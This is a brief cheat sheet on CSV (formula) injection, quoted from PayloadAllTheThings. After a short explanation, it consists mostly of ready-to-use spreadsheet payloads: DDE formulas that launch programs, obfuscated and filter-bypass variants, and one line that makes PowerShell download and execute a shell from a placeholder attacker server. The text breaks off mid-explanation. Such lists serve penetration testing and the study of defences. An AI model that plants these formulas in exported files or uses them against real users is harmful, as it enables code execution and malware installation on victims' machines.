# CSV Injection — Tips

2 tips, payloads and methodology notes.

## CSV Injection

> Many web applications allow the user to download content such as templates for invoices or user settings to a CSV file. Many users choose to open the CSV file in either Excel, Libre Office or Open Office. When a web application does not properly validate the contents of the CSV file, it could lead to contents of a cell or many cells being executed.

> Source: PayloadAllTheThings

---

## CSV Injection — Methodology

CSV Injection, also known as Formula Injection, is a security vulnerability that occurs when untrusted input is included in a CSV file. Any formula can be started with:

```text
= + – @
```

Basic exploits with **Dynamic Data Exchange**. * Spawn a calc

```text
DDE ("cmd";"/C calc";"!A0")A0 @SUM(1+1)*cmd|' /C calc'!A0 =2+5+cmd|' /C calc'!A0 =cmd|' /C calc'!'A1'
```

* PowerShell download and execute

```text
=cmd|'/C powershell IEX(wget attacker_server/shell.exe)'!A0
```

* Prefix obfuscation and command chaining

```text
=AAAA+BBBB-CCCC&"Hello"/12345&cmd|'/c calc.exe'!A =cmd|'/c calc.exe'!A*cmd|'/c calc.exe'!A = cmd|'/c calc.exe'!A
```

* Using rundll32 instead of cmd

```text
=rundll32|'URL.dll,OpenURL calc.exe'!A =rundll321234567890abcdefghijklmnopqrstuvwxyz|'URL.dll,OpenURL calc.exe'!A
```

* Using null characters to bypass dictionary filters. Since they are not spaces, they are ignored when executed.

```text
= C m D | '/ c c al c . e x e ' ! A
```

Technical details of the above payloads: * `cmd` is the name the server can respond to whenever a client is trying to access the server * `/C` calc is the file name which in our case is the calc(i.e the calc.exe) * `!A0` is the item name that …

> Source: PayloadAllTheThings
